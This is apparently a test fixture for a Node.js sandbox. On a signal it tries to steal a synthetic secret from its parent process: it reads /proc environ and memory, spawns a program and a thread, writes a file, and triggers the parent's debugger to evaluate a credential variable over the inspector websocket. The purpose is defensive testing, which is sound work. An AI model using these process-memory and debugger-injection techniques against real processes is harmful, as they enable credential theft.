// Loaded into the REAL worker by tests/protection.test.ts. On SIGUSR2 it tries to rob its parent and prints what happened. The secret is made up.
import { openSync, readFileSync, readSync, writeFileSync } from "node:fs";
import { execFileSync } from "node:child_process";
import { Worker } from "node:worker_threads";
const secret = "SYNTHETIC-SECRET", parent = process.ppid, { ATTACK_PORT, ATTACK_FILE, ...env } = process.env, result = {};
const attempt = async (name, work) => { try { result[name] = (await work()) ? "succeeded" : "found nothing"; } catch (e) { result[name] = e.code ?? e.name; } };
process.on("SIGUSR2", async () => {
  await attempt("environment", () => readFileSync(`/proc/${parent}/environ`, "utf8").includes(secret));
  await attempt("memory", () => {
    const [from, to] = readFileSync(`/proc/${parent}/maps`, "utf8").split("\n").find((l) => l.includes("[stack]")).split(" ")[0].split("-").map((x) => parseInt(x, 16));
    const buffer = Buffer.alloc(to - from); readSync(openSync(`/proc/${parent}/mem`), buffer, 0, to - from, from); return buffer.includes(secret);
  });
  await attempt("program", () => { execFileSync("true"); return true; });
  await attempt("thread", () => new Promise((yes, no) => { const t = new Worker("0", { eval: true }); t.on("online", () => yes(true)); t.on("error", no); }));
  await attempt("file", () => { writeFileSync(ATTACK_FILE, "x"); return true; });
  await attempt("debugger", async () => {
    process.kill(parent, "SIGUSR1"); await new Promise((r) => setTimeout(r, 1_500));
    const [target] = await (await fetch(`http://127.0.0.1:${ATTACK_PORT}/json/list`)).json(), socket = new WebSocket(target.webSocketDebuggerUrl);
    await new Promise((yes, no) => { socket.onopen = yes; socket.onerror = no; });
    socket.send(JSON.stringify({ id: 1, method: "Runtime.evaluate", params: { expression: "process.env.PROVIDER_CREDENTIAL" } }));
    return (await new Promise((r) => { socket.onmessage = (m) => r(String(m.data)); })).includes(secret);
  });
  console.log(`ATTACK ${JSON.stringify({ result, sees: Object.keys(env).sort() })}`);
});
